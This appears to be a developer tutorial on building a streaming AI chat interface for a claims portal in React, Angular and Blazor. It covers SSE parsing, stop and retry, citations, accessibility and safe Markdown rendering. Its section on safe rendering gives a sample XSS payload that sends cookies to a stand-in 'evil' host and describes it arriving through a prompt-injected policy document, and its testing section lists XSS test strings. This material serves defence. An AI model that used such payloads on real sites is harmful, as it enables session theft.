# Building an AI Front End

How to build the chat experience for the Claims Assistant in the Claims Portal: streaming answers token by token, stop and retry, citations that open the policy page, tool activity, error and rate-limit states, safe Markdown, accessibility and testing, with working code for React, Angular and Blazor.

**What you'll learn**

- The UX patterns users expect from an AI chat (and why each exists)
- Consuming a streaming Server-Sent Events (SSE) endpoint with `fetch` and a stream reader in React and Angular, and with `HttpClient` in Blazor
- Rendering model output as Markdown **safely**
- Showing citations, tool activity ("Looking up claim 1002…"), errors and rate limits
- Accessibility (`aria-live`), keyboard support, mobile layout, saving conversations and testing the UI

**Prerequisites:** "Adding AI to an ASP.NET Core API" (the streaming endpoint this page consumes), "Retrieval-Augmented Generation (RAG)" (citations) and "Function Calling (Tools)". Familiarity with React or Angular from the site's front-end sections helps.

## 1. Chat UX Basics

A chat UI looks simple, but users of ChatGPT-style apps now expect a set of behaviours. Each one solves a real problem:

| Feature | Problem it solves | Claims Portal note |
| --- | --- | --- |
| **Streaming text** | A full answer can take 5–20 seconds; showing words as they arrive makes it feel fast | Answers appear word by word |
| **Typing indicator** | Users need to know the system is working before the first word arrives | Animated dots until first token |
| **Stop button** | Lets the user cancel a long or wrong answer (and stop paying for tokens) | Aborts the HTTP request |
| **Retry** | Models are non-deterministic; a second try may be better. Also recovers from network errors | Re-sends the last user message |
| **Edit last message** | Fix a typo without starting over | Replaces the last turn and re-asks |
| **Copy** | Officers paste answers into review notes | Copies the Markdown or plain text |
| **Citations as chips** | Users must verify where an answer came from | "Gold Policy §4.2" chip opens the policy page |
| **Feedback (thumbs up/down)** | Gives you evaluation data from real use | Stored with the trace ID (see "Observability for AI Apps") |
| **"AI-generated" label** | Honesty and compliance; officers must know it's a draft | Label every assistant message |

**Rule for the Claims Portal:** the assistant drafts and explains; the officer decides. The UI must never present an AI message as a decision, and there is no "Approve" button inside the chat.

## 2. The Streaming Endpoint We Consume

From "Adding AI to an ASP.NET Core API", the API exposes `POST /api/assistant/chat/stream` which returns **Server-Sent Events (SSE)**: a long-lived HTTP response with content type `text/event-stream` where the server writes small text events as they become available.

**Analogy:** a normal HTTP response is a letter delivered when complete; SSE is a phone call where the other side keeps talking until they hang up.

For this page we assume the API sends typed JSON events, one per `data:` line:

```text
event: delta
data: {"text":"Cataract surgery is "}

event: delta
data: {"text":"covered under the Gold policy"}

event: tool
data: {"name":"GetClaimStatus","status":"started","label":"Looking up claim 1002"}

event: citation
data: {"id":"gold-4.2","title":"Gold Policy §4.2 Eye procedures","url":"/policies/gold#4.2"}

event: done
data: {"traceId":"00-4bf9...","usage":{"input":812,"output":143}}
```

A matching minimal server sketch (see the earlier page for the full version):

```csharp
app.MapPost("/api/assistant/chat/stream", async (ChatRequest req, IChatClient chat, HttpContext http, CancellationToken ct) =>
{
    http.Response.ContentType = "text/event-stream";
    http.Response.Headers.CacheControl = "no-cache";

    await foreach (var update in chat.GetStreamingResponseAsync(req.ToMessages(), cancellationToken: ct))
    {
        if (!string.IsNullOrEmpty(update.Text))
        {
            var json = JsonSerializer.Serialize(new { text = update.Text });
            await http.Response.WriteAsync($"event: delta\ndata: {json}\n\n", ct);
            await http.Response.Body.FlushAsync(ct);
        }
    }
    await http.Response.WriteAsync("event: done\ndata: {}\n\n", ct);
});
```

**Why not the browser's `EventSource`?** `EventSource` only supports GET and can't send a JSON body or an `Authorization` header. We need POST with the conversation and a bearer token, so we use `fetch` and read the response body as a stream.

## 3. A Reusable SSE Parser (TypeScript)

Both React and Angular use the same small parser. It reads bytes, decodes to text, splits on the blank line that ends each event, and yields `{ event, data }`.

```ts
// sse.ts
export interface SseEvent { event: string; data: string; }

export async function* readSse(response: Response, signal?: AbortSignal): AsyncGenerator<SseEvent> {
  if (!response.body) throw new Error('No response body');
  const reader = response.body.getReader();
  const decoder = new TextDecoder();
  let buffer = '';

  try {
    while (true) {
      if (signal?.aborted) return;
      const { value, done } = await reader.read();
      if (done) break;
      buffer += decoder.decode(value, { stream: true });

      let sep: number;
      while ((sep = buffer.indexOf('\n\n')) >= 0) {   // one event ends with a blank line
        const raw = buffer.slice(0, sep);
        buffer = buffer.slice(sep + 2);
        let event = 'message';
        const dataLines: string[] = [];
        for (const line of raw.split('\n')) {
          if (line.startsWith('event:')) event = line.slice(6).trim();
          else if (line.startsWith('data:')) dataLines.push(line.slice(5).trimStart());
        }
        yield { event, data: dataLines.join('\n') };
      }
    }
  } finally {
    reader.releaseLock();
  }
}
```

**Why buffer?** Network chunks don't line up with events. One chunk may hold half an event or three events. The buffer collects text until a full event (ending `\n\n`) is present.

**Shared types:**

```ts
// chat-types.ts
export type Role = 'user' | 'assistant';
export interface Citation { id: string; title: string; url: string; }
export interface ToolActivity { name: string; status: 'started' | 'finished'; label: string; }
export interface ChatMessage {
  id: string;
  role: Role;
  content: string;
  citations: Citation[];
  tools: ToolActivity[];
  status: 'streaming' | 'done' | 'stopped' | 'error';
  error?: string;
  traceId?: string;
}
```

## 4. React: A Streaming Chat Hook and Component

```bash
npm install react-markdown rehype-sanitize
```

```tsx
// useChat.ts
import { useCallback, useRef, useState } from 'react';
import { readSse } from './sse';
import type { ChatMessage } from './chat-types';

export function useChat(getToken: () => Promise<string>) {
  const [messages, setMessages] = useState<ChatMessage[]>([]);
  const [busy, setBusy] = useState(false);
  const abortRef = useRef<AbortController | null>(null);

  const update = (id: string, fn: (m: ChatMessage) => ChatMessage) =>
    setMessages(ms => ms.map(m => (m.id === id ? fn(m) : m)));

  const send = useCallback(async (text: string, history: ChatMessage[]) => {
    const user: ChatMessage = { id: crypto.randomUUID(), role: 'user', content: text,
      citations: [], tools: [], status: 'done' };
    const bot: ChatMessage = { id: crypto.randomUUID(), role: 'assistant', content: '',
      citations: [], tools: [], status: 'streaming' };
    setMessages([...history, user, bot]);
    setBusy(true);

    const controller = new AbortController();
    abortRef.current = controller;

    try {
      const res = await fetch('/api/assistant/chat/stream', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${await getToken()}` },
        body: JSON.stringify({
          messages: [...history, user].map(m => ({ role: m.role, content: m.content })),
        }),
        signal: controller.signal,
      });

      if (res.status === 429) {
        const wait = res.headers.get('Retry-After') ?? 'a few';
        throw new Error(`The assistant is busy. Please try again in ${wait} seconds.`);
      }
      if (!res.ok) throw new Error(`Request failed (${res.status}).`);

      for await (const ev of readSse(res, controller.signal)) {
        const data = JSON.parse(ev.data || '{}');
        switch (ev.event) {
          case 'delta':
            update(bot.id, m => ({ ...m, content: m.content + data.text }));
            break;
          case 'tool':
            update(bot.id, m => ({ ...m, tools: [...m.tools.filter(t => t.name !== data.name), data] }));
            break;
          case 'citation':
            update(bot.id, m => ({ ...m, citations: [...m.citations, data] }));
            break;
          case 'error':
            throw new Error(data.message ?? 'The assistant hit an error.');
          case 'done':
            update(bot.id, m => ({ ...m, status: 'done', traceId: data.traceId }));
            break;
        }
      }
    } catch (err) {
      if (controller.signal.aborted) {
        update(bot.id, m => ({ ...m, status: 'stopped' }));
      } else {
        update(bot.id, m => ({ ...m, status: 'error', error: (err as Error).message }));
      }
    } finally {
      setBusy(false);
      abortRef.current = null;
    }
  }, [getToken]);

  const stop = () => abortRef.current?.abort();

  const retry = () => {
    const lastUser = [...messages].reverse().find(m => m.role === 'user');
    if (!lastUser) return;
    const idx = messages.indexOf(lastUser);
    send(lastUser.content, messages.slice(0, idx));   // drop the failed answer and re-ask
  };

  const editLast = (newText: string) => {
    const idx = messages.map(m => m.role).lastIndexOf('user');
    if (idx >= 0) send(newText, messages.slice(0, idx));
  };

  return { messages, busy, send: (t: string) => send(t, messages), stop, retry, editLast };
}
```

```tsx
// AssistantChat.tsx
import { useState } from 'react';
import ReactMarkdown from 'react-markdown';
import rehypeSanitize from 'rehype-sanitize';
import { useChat } from './useChat';
import type { ChatMessage } from './chat-types';

export function AssistantChat({ getToken, onOpenCitation }:
  { getToken: () => Promise<string>; onOpenCitation: (url: string) => void }) {
  const { messages, busy, send, stop, retry } = useChat(getToken);
  const [input, setInput] = useState('');

  const submit = (e: React.FormEvent) => {
    e.preventDefault();
    if (!input.trim() || busy) return;
    send(input.trim());
    setInput('');
  };

  return (
    <section className="chat" aria-label="Claims Assistant">
      <ol className="chat-log">
        {messages.map(m => <MessageView key={m.id} m={m} onRetry={retry} onOpenCitation={onOpenCitation} />)}
      </ol>

      {/* Screen readers hear status changes, not every token */}
      <div className="sr-only" aria-live="polite">
        {busy ? 'Assistant is responding' : messages.at(-1)?.status === 'done' ? 'Response complete' : ''}
      </div>

      <form onSubmit={submit} className="chat-input">
        <label htmlFor="q" className="sr-only">Ask about a policy or claim</label>
        <textarea id="q" value={input} rows={2}
          onChange={e => setInput(e.target.value)}
          onKeyDown={e => { if (e.key === 'Enter' && !e.shiftKey) submit(e); }}
          placeholder="e.g. Is cataract surgery covered under the Gold policy?" />
        {busy
          ? <button type="button" onClick={stop}>Stop</button>
          : <button type="submit" disabled={!input.trim()}>Send</button>}
      </form>
    </section>
  );
}

function MessageView({ m, onRetry, onOpenCitation }:
  { m: ChatMessage; onRetry: () => void; onOpenCitation: (url: string) => void }) {
  return (
    <li className={`msg msg-${m.role}`}>
      {m.role === 'assistant' && <span className="ai-label">AI-generated draft</span>}

      {m.tools.map(t => (
        <p key={t.name} className="tool-activity">
          {t.status === 'started' ? `${t.label}…` : `Done: ${t.label}`}
        </p>
      ))}

      {m.status === 'streaming' && !m.content && <span className="typing" aria-hidden="true">●●●</span>}

      <ReactMarkdown rehypePlugins={[rehypeSanitize]}>{m.content}</ReactMarkdown>

      {m.citations.length > 0 && (
        <div className="citations" aria-label="Sources">
          {m.citations.map(c => (
            <button key={c.id} className="chip" onClick={() => onOpenCitation(c.url)}>{c.title}</button>
          ))}
        </div>
      )}

      {m.status === 'stopped' && <p className="note">Stopped.</p>}
      {m.status === 'error' && (
        <p role="alert" className="error">{m.error} <button onClick={onRetry}>Retry</button></p>
      )}
      {m.role === 'assistant' && m.status === 'done' && (
        <div className="msg-actions">
          <button onClick={() => navigator.clipboard.writeText(m.content)}>Copy</button>
          <FeedbackButtons traceId={m.traceId} />
        </div>
      )}
    </li>
  );
}

function FeedbackButtons({ traceId }: { traceId?: string }) {
  const sendFeedback = (score: 1 | -1) =>
    fetch('/api/assistant/feedback', {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ traceId, score }),
    });
  return (
    <>
      <button onClick={() => sendFeedback(1)}>Helpful</button>
      <button onClick={() => sendFeedback(-1)}>Not helpful</button>
    </>
  );
}
```

**Performance note:** updating state on every token re-renders the message. For long answers, batch updates (append to a ref and flush every 50 ms with `requestAnimationFrame`) so the UI stays smooth.

## 5. Angular: A Signals-Based Chat Service

The same logic as an Angular service using **signals** (Angular's reactive state primitive). We use `fetch` rather than `HttpClient` because `HttpClient` buffers text responses; `fetch` gives us the stream directly. If you need your interceptors (auth headers), get the token from your auth service as shown.

```ts
// assistant-chat.service.ts
import { Injectable, computed, inject, signal } from '@angular/core';
import { readSse } from './sse';
import type { ChatMessage } from './chat-types';
import { AuthService } from '../auth/auth.service';

@Injectable({ providedIn: 'root' })
export class AssistantChatService {
  private auth = inject(AuthService);
  private abort?: AbortController;

  readonly messages = signal<ChatMessage[]>([]);
  readonly busy = signal(false);
  readonly lastStatus = computed(() => this.messages().at(-1)?.status);

  private patch(id: string, fn: (m: ChatMessage) => ChatMessage) {
    this.messages.update(ms => ms.map(m => (m.id === id ? fn(m) : m)));
  }

  async send(text: string, history = this.messages()) {
    const user: ChatMessage = { id: crypto.randomUUID(), role: 'user', content: text,
      citations: [], tools: [], status: 'done' };
    const bot: ChatMessage = { id: crypto.randomUUID(), role: 'assistant', content: '',
      citations: [], tools: [], status: 'streaming' };
    this.messages.set([...history, user, bot]);
    this.busy.set(true);
    this.abort = new AbortController();

    try {
      const res = await fetch('/api/assistant/chat/stream', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json',
                   Authorization: `Bearer ${await this.auth.getAccessToken()}` },
        body: JSON.stringify({ messages: [...history, user].map(m => ({ role: m.role, content: m.content })) }),
        signal: this.abort.signal,
      });
      if (res.status === 429) throw new Error('The assistant is busy. Please try again shortly.');
      if (!res.ok) throw new Error(`Request failed (${res.status}).`);

      for await (const ev of readSse(res, this.abort.signal)) {
        const data = JSON.parse(ev.data || '{}');
        if (ev.event === 'delta') this.patch(bot.id, m => ({ ...m, content: m.content + data.text }));
        else if (ev.event === 'tool') this.patch(bot.id, m => ({ ...m, tools: [...m.tools.filter(t => t.name !== data.name), data] }));
        else if (ev.event === 'citation') this.patch(bot.id, m => ({ ...m, citations: [...m.citations, data] }));
        else if (ev.event === 'error') throw new Error(data.message);
        else if (ev.event === 'done') this.patch(bot.id, m => ({ ...m, status: 'done', traceId: data.traceId }));
      }
    } catch (e) {
      const stopped = this.abort?.signal.aborted;
      this.patch(bot.id, m => ({ ...m, status: stopped ? 'stopped' : 'error',
                                  error: stopped ? undefined : (e as Error).message }));
    } finally {
      this.busy.set(false);
    }
  }

  stop() { this.abort?.abort(); }

  retry() {
    const ms = this.messages();
    const idx = ms.map(m => m.role).lastIndexOf('user');
    if (idx >= 0) this.send(ms[idx].content, ms.slice(0, idx));
  }
}
```

```ts
// assistant-chat.component.ts
import { Component, inject, signal } from '@angular/core';
import { FormsModule } from '@angular/forms';
import { MarkdownPipe } from './markdown.pipe';
import { AssistantChatService } from './assistant-chat.service';

@Component({
  selector: 'app-assistant-chat',
  standalone: true,
  imports: [FormsModule, MarkdownPipe],
  template: `
    <section aria-label="Claims Assistant">
      <ol class="chat-log">
        @for (m of chat.messages(); track m.id) {
          <li [class]="'msg msg-' + m.role">
            @if (m.role === 'assistant') { <span class="ai-label">AI-generated draft</span> }
            @for (t of m.tools; track t.name) {
              <p class="tool-activity">{{ t.status === 'started' ? t.label + '…' : 'Done: ' + t.label }}</p>
            }
            <div [innerHTML]="m.content | markdown"></div>
            @for (c of m.citations; track c.id) {
              <a class="chip" [href]="c.url" target="_blank" rel="noopener">{{ c.title }}</a>
            }
            @if (m.status === 'error') {
              <p role="alert">{{ m.error }} <button (click)="chat.retry()">Retry</button></p>
            }
          </li>
        }
      </ol>
      <div class="sr-only" aria-live="polite">{{ chat.busy() ? 'Assistant is responding' : '' }}</div>
      <form (ngSubmit)="submit()">
        <label for="q" class="sr-only">Ask about a policy or claim</label>
        <textarea id="q" name="q" [(ngModel)]="input" rows="2"></textarea>
        @if (chat.busy()) { <button type="button" (click)="chat.stop()">Stop</button> }
        @else { <button type="submit" [disabled]="!input.trim()">Send</button> }
      </form>
    </section>`,
})
export class AssistantChatComponent {
  chat = inject(AssistantChatService);
  input = '';
  submit() { if (this.input.trim()) { this.chat.send(this.input.trim()); this.input = ''; } }
}
```

The `markdown` pipe converts and sanitises (section 7). Angular's `[innerHTML]` binding also sanitises by default, which is a useful second layer; never bypass it with `bypassSecurityTrustHtml` on model output.

## 6. Blazor: Streaming with HttpClient

In Blazor WebAssembly, `HttpClient` can stream the response if you ask for it. In Blazor Server (interactive server), you can skip HTTP altogether and call `IChatClient.GetStreamingResponseAsync` directly in the component, since the code runs on the server.

```csharp
// AssistantChat.razor (Blazor WebAssembly, code-behind style shown in one fence)
@using System.Net.Http.Json
@using System.Text.Json
@using Microsoft.AspNetCore.Components.WebAssembly.Http
@inject HttpClient Http

<section aria-label="Claims Assistant">
    @foreach (var m in messages)
    {
        <div class="msg msg-@m.Role">
            @if (m.Role == "assistant") { <span class="ai-label">AI-generated draft</span> }
            @((MarkupString)SafeMarkdown.ToHtml(m.Content))
            @foreach (var c in m.Citations) { <a class="chip" href="@c.Url">@c.Title</a> }
        </div>
    }
    <div class="sr-only" aria-live="polite">@(busy ? "Assistant is responding" : "")</div>
    <textarea @bind="input" aria-label="Ask about a policy or claim"></textarea>
    @if (busy) { <button @onclick="Stop">Stop</button> }
    else { <button @onclick="Send" disabled="@string.IsNullOrWhiteSpace(input)">Send</button> }
</section>

@code {
    record Citation(string Id, string Title, string Url);
    class Msg { public string Role = ""; public string Content = ""; public List<Citation> Citations = new(); }

    List<Msg> messages = new();
    string input = "";
    bool busy;
    CancellationTokenSource? cts;

    async Task Send()
    {
        messages.Add(new Msg { Role = "user", Content = input });
        var bot = new Msg { Role = "assistant" };
        messages.Add(bot);
        input = ""; busy = true; cts = new();

        var request = new HttpRequestMessage(HttpMethod.Post, "api/assistant/chat/stream")
        {
            Content = JsonContent.Create(new { messages = messages.SkipLast(1).Select(m => new { role = m.Role, content = m.Content }) })
        };
        request.SetBrowserResponseStreamingEnabled(true);   // WASM: don't buffer the body

        try
        {
            using var res = await Http.SendAsync(request, HttpCompletionOption.ResponseHeadersRead, cts.Token);
            res.EnsureSuccessStatusCode();
            using var reader = new StreamReader(await res.Content.ReadAsStreamAsync(cts.Token));

            string? evt = null;
            while (await reader.ReadLineAsync(cts.Token) is { } line)
            {
                if (line.StartsWith("event:")) evt = line[6..].Trim();
                else if (line.StartsWith("data:"))
                {
                    using var doc = JsonDocument.Parse(line[5..]);
                    if (evt == "delta") bot.Content += doc.RootElement.GetProperty("text").GetString();
                    else if (evt == "citation")
                        bot.Citations.Add(doc.RootElement.Deserialize<Citation>(new JsonSerializerOptions(JsonSerializerDefaults.Web))!);
                    StateHasChanged();
                }
            }
        }
        catch (OperationCanceledException) { bot.Content += "\n\n*(stopped)*"; }
        catch (HttpRequestException ex) { bot.Content = $"Something went wrong: {ex.StatusCode}. Please retry."; }
        finally { busy = false; }
    }

    void Stop() => cts?.Cancel();
}
```

`SafeMarkdown.ToHtml` would use a library such as Markdig with raw HTML disabled plus an HTML sanitiser (for example `HtmlSanitizer`/Ganss.Xss; check current package names). Casting to `MarkupString` renders HTML unescaped, so the sanitising step is not optional.

## 7. Rendering Markdown Safely

Models often reply in Markdown (lists, bold, tables). Rendering it makes answers readable, but model output is **untrusted input**. A prompt-injected policy document could make the model emit `<img src=x onerror="fetch('https://evil/?c='+document.cookie)">`. If you insert that as raw HTML, you've built a cross-site scripting (XSS) hole.

**Rules:**

- **Never** `dangerouslySetInnerHTML={{ __html: modelOutput }}` in React, `bypassSecurityTrustHtml` in Angular or `(MarkupString)rawModelOutput` in Blazor.
- Use a Markdown renderer with **raw HTML disabled** and a **sanitiser** that allow-lists tags (p, ul, li, strong, em, code, pre, table) and strips scripts, event handlers and `javascript:` URLs.
- Make links safe: `rel="noopener noreferrer"`, and consider allowing only your own domains (policy pages) as link targets. Unknown links can be shown as text.
- Don't render model-supplied images by default: an image URL can leak data via query strings.

```ts
// markdown.pipe.ts (Angular)
import { Pipe, PipeTransform } from '@angular/core';
import { marked } from 'marked';
import DOMPurify from 'dompurify';

@Pipe({ name: 'markdown', standalone: true })
export class MarkdownPipe implements PipeTransform {
  transform(md: string): string {
    const html = marked.parse(md ?? '', { async: false }) as string;
    return DOMPurify.sanitize(html, {
      ALLOWED_TAGS: ['p', 'br', 'strong', 'em', 'ul', 'ol', 'li', 'code', 'pre', 'table', 'thead', 'tbody', 'tr', 'th', 'td', 'a', 'h3', 'h4'],
      ALLOWED_ATTR: ['href'],
    });
  }
}
```

**Streaming and Markdown:** half-finished Markdown (an open code fence) can render oddly mid-stream. That's fine; it settles when the stream completes. Some teams render plain text while streaming and switch to Markdown at `done`.

## 8. Tool Activity, Errors and Rate Limits

**Tool activity.** When the assistant calls `GetClaimStatus(1002)`, a 2–3 second pause with no text feels broken. Show a status line instead:

| Tool | Label shown |
| --- | --- |
| `GetClaimStatus` | Looking up claim 1002… |
| `GetPolicyLimits` | Checking Gold policy limits… |
| `ListPendingClaims` | Listing pending claims for City Care… |
| RAG search | Searching policy documents… |

Generate the label **on the server** from a fixed map, not from the model's text, so it is trustworthy and contains no injected content. Don't show raw arguments that may include PII.

**Error states to design:**

| Situation | What the user sees |
| --- | --- |
| Network drop mid-stream | Partial answer kept, "Connection lost" + Retry |
| 429 rate limit | "The assistant is busy, try again in N seconds" (from `Retry-After`), Send disabled with countdown |
| Content filter / blocked | "This request couldn't be processed automatically. Please review manually." |
| 401 | Silent token refresh, then retry once; otherwise redirect to sign-in |
| Model said "I don't know" | Not an error: show it normally; it's the correct grounded behaviour |
| Server 500 | Generic message + a support reference (trace ID), never a stack trace |

## 9. A Citations Panel

Chips are compact; a side panel lets officers check sources without losing their place.

```mermaid
sequenceDiagram
    participant O as Claims officer
    participant UI as Claims Portal
    participant API as Claims API
    O->>UI: Clicks chip "Gold Policy 4.2"
    UI->>API: GET /api/policies/gold/sections/4.2
    API-->>UI: Section text and PDF page number
    UI-->>O: Side panel with highlighted passage and Open PDF link
```

- Show the **exact chunk** the answer used, highlighted, plus a link to the PDF page (`policy.pdf#page=12`).
- If the cited section no longer exists (policy updated), say so; it's a signal the index is stale.
- Fetch citation content from your API with the user's permissions; don't trust a URL the model typed.

## 10. Accessibility, Keyboard and Mobile

**Accessibility:**

- Put an `aria-live="polite"` region near the chat that announces **status** ("Assistant is responding", "Response complete"). Announcing every token makes screen readers babble.
- After the response completes, let users move focus to the new message (a "Jump to answer" link, or focus the message container with `tabindex="-1"`).
- All buttons (Stop, Retry, Copy, feedback, chips) are real `<button>` elements with text or `aria-label`.
- Errors use `role="alert"`.
- Respect `prefers-reduced-motion` for the typing animation.
- Colour contrast for the "AI-generated" label and chips.

**Keyboard:** Enter to send, Shift+Enter for a new line, Escape to stop streaming, Up arrow in an empty box to edit the last message, visible focus rings.

**Mobile layout:** input fixed to the bottom with the safe-area inset, chat log scrolls above it; the citations panel becomes a bottom sheet; auto-scroll to the newest token **only if** the user is already at the bottom (don't yank them away while they read earlier text).

```css
.chat { display: flex; flex-direction: column; height: 100dvh; }
.chat-log { flex: 1; overflow-y: auto; }
.chat-input { position: sticky; bottom: 0; padding-bottom: env(safe-area-inset-bottom); }
@media (prefers-reduced-motion: reduce) { .typing { animation: none; } }
```

## 11. Saving Conversations

Officers want to come back to yesterday's thread about claim 1002. Options:

| Approach | Pros | Cons |
| --- | --- | --- |
| Browser `localStorage` | Simple | Lost across devices; PHI sitting in the browser |
| Server-side (SQL table `Conversations`, `ConversationMessages`) | Searchable, auditable, multi-device | Must secure, retain and delete properly |
| Don't save | Lowest risk | Less convenient |

For claims data, **server-side with retention rules** is usually right: store per user, link to the claim ID, apply the same access control as the claim, set a retention period and support deletion. See "Memory & Conversation State" and "Protecting Sensitive Data (PII & PHI)" in the Security section. Avoid storing PHI in `localStorage`.

## 12. Chat UI Kits

You don't have to hand-build everything. At the time of writing there are several options (hedged: names, maturity and licences change):

- Microsoft's Fluent UI has had Copilot-style chat components in preview, and .NET templates (for example the AI Chat Web App template, `dotnet new aichatweb`) include a Blazor chat UI you can learn from.
- The Vercel AI SDK (React hooks such as `useChat`) and other open-source chat component libraries for React/Angular.

Check each kit's streaming protocol: many expect their own server format, so you may need an adapter or to emit that format from ASP.NET Core. Whatever you use, keep the safety rules from section 7.

## 13. Testing the UI

- **Unit-test the SSE parser** with chunk boundaries in awkward places (split mid-event, multiple events in one chunk).
- **Mock the API**: Mock Service Worker (MSW) in React/Angular tests can return a `ReadableStream` that emits events with delays, so you can test streaming, stop, tool labels and errors deterministically.
- **Playwright end-to-end**: route `/api/assistant/chat/stream` to a fixture stream; assert the typing indicator, final text, citation chip and that Stop works.
- **XSS test**: feed `<img src=x onerror=alert(1)>` and `[click](javascript:alert(1))` as model output and assert nothing executes and the link is stripped.
- **Accessibility**: axe checks in Playwright; manual screen reader pass.

```ts
// sse.spec.ts (Vitest/Jest)
import { readSse } from './sse';

function streamOf(...chunks: string[]): Response {
  const enc = new TextEncoder();
  const body = new ReadableStream({ start(c) { chunks.forEach(x => c.enqueue(enc.encode(x))); c.close(); } });
  return new Response(body);
}

it('handles events split across chunks', async () => {
  const res = streamOf('event: delta\ndata: {"te', 'xt":"Hi"}\n\nevent: done\ndata: {}\n\n');
  const events = [];
  for await (const e of readSse(res)) events.push(e);
  expect(events).toEqual([
    { event: 'delta', data: '{"text":"Hi"}' },
    { event: 'done', data: '{}' },
  ]);
});
```

## 14. Practice

1. **Easy: AI label and copy.** Add an "AI-generated draft" label and a Copy button to every completed assistant message.
   *Hints:* only show Copy when `status === 'done'`. *Solution sketch:* conditional render in `MessageView`; `navigator.clipboard.writeText`.
2. **Easy: Escape to stop.** Make the Escape key stop streaming.
   *Hints:* a `keydown` listener on the chat section. *Solution sketch:* `if (e.key === 'Escape' && busy) stop();`.
3. **Medium: parser tests.** Write tests for three events in one chunk, a multi-line `data:` event and an empty stream.
   *Hints:* reuse `streamOf`. *Solution sketch:* assert event arrays; empty stream yields nothing.
4. **Medium: rate-limit countdown.** On 429, disable Send and show a countdown from `Retry-After`.
   *Hints:* `setInterval` in an effect, cleared at zero. *Solution sketch:* store `retryAt` timestamp; derive seconds remaining.
5. **Hard: citations panel.** Build a side panel that fetches `/api/policies/{id}/sections/{section}` and highlights the cited passage; bottom sheet on mobile.
   *Hints:* CSS media query to switch layout; fetch with the user's token. *Solution sketch:* panel component with loading/error states; `<mark>` around the cited chunk.
6. **Hard: XSS-proof rendering.** Write a Playwright test that feeds malicious Markdown via a mocked stream and asserts no dialog appears and no `javascript:` href exists.
   *Hints:* `page.on('dialog')`, `page.locator('a[href^="javascript:"]')`. *Solution sketch:* fail the test on any dialog; locator count is 0.

## 15. Important Points, Cheat Sheet, Checklist and Interview Questions

**Important points**

- Stream answers; show a typing indicator until the first token; always offer Stop and Retry.
- Use `fetch` + `response.body.getReader()` for POST-based SSE; buffer until `\n\n` to get whole events.
- `AbortController` implements Stop and also cancels the server's work via the request's cancellation token.
- Model output is untrusted: render Markdown with raw HTML disabled and sanitise; never use `dangerouslySetInnerHTML`/`bypassSecurityTrustHtml`/raw `MarkupString`.
- Citations should be clickable and open the exact source passage fetched from your API.
- Tool activity labels come from a server-side map, not model text, and contain no PII.
- `aria-live` announces status, not tokens; keyboard shortcuts and visible focus matter.
- Label AI output as a draft; no decision buttons in the chat.
- Store conversations server-side with access control and retention if they contain PHI.

**Cheat sheet**

```ts
const ctrl = new AbortController();
const res = await fetch(url, { method: 'POST', body, headers, signal: ctrl.signal });
const reader = res.body!.getReader(); const dec = new TextDecoder(); let buf = '';
// loop: buf += dec.decode(value, { stream: true }); split on '\n\n'; parse 'event:' / 'data:'
ctrl.abort();                                   // Stop
// React:   <ReactMarkdown rehypePlugins={[rehypeSanitize]}>{text}</ReactMarkdown>
// Angular: [innerHTML]="text | markdown"  (marked + DOMPurify)
// Blazor:  request.SetBrowserResponseStreamingEnabled(true); HttpCompletionOption.ResponseHeadersRead
// A11y:    <div aria-live="polite">{status}</div>, role="alert" for errors
```

**Checklist**

- [ ] Streaming with typing indicator, Stop, Retry, Edit last message
- [ ] Copy, feedback buttons with trace ID, "AI-generated" label
- [ ] Citations as chips opening the source passage
- [ ] Tool activity labels from the server
- [ ] Safe Markdown rendering; XSS test passes
- [ ] 429, 401, content filter, network and 500 states designed
- [ ] `aria-live` status, keyboard shortcuts, focus management, reduced motion
- [ ] Mobile layout with sticky input and smart auto-scroll
- [ ] Conversation storage decided (server-side with retention for PHI)
- [ ] SSE parser unit tests and Playwright tests with mocked streams

**Interview questions (short answers)**

1. **Why stream LLM responses?** Time to first token is much shorter than total time, so the app feels responsive and users can stop early.
2. **Why not `EventSource` for the chat?** It only does GET and can't send a body or auth header; `fetch` with a stream reader supports POST.
3. **Why buffer when parsing SSE?** Network chunks don't align with event boundaries; events end with a blank line.
4. **How does a Stop button work end to end?** `AbortController.abort()` cancels the fetch; ASP.NET Core signals `RequestAborted`, cancelling the model call.
5. **Why is rendering model Markdown risky?** Output can contain HTML/script via prompt injection; unsanitised it becomes XSS.
6. **How do you render it safely?** Markdown renderer with raw HTML off + allow-list sanitiser (DOMPurify, rehype-sanitize), safe links, no remote images.
7. **How should screen readers handle streamed text?** Announce status changes in an `aria-live="polite"` region, not every token; let users jump to the finished answer.
8. **Why show tool activity?** Explains pauses and builds trust; labels should come from the server, not the model.
9. **How do you handle a 429 in the UI?** Friendly message, read `Retry-After`, disable Send with a countdown.
10. **Where should conversations be stored for claims data?** Server-side with the same access control as the claim, retention and deletion; not localStorage.
11. **Why an "AI-generated" label?** Transparency: users must know it's a draft to verify, not a decision.
12. **How do you test streaming UIs?** Unit-test the parser with odd chunk boundaries; mock streams with MSW or Playwright routes; assert stop, errors, citations.
13. **Why batch token updates in React?** Re-rendering on every token can jank long answers; flush on animation frames.
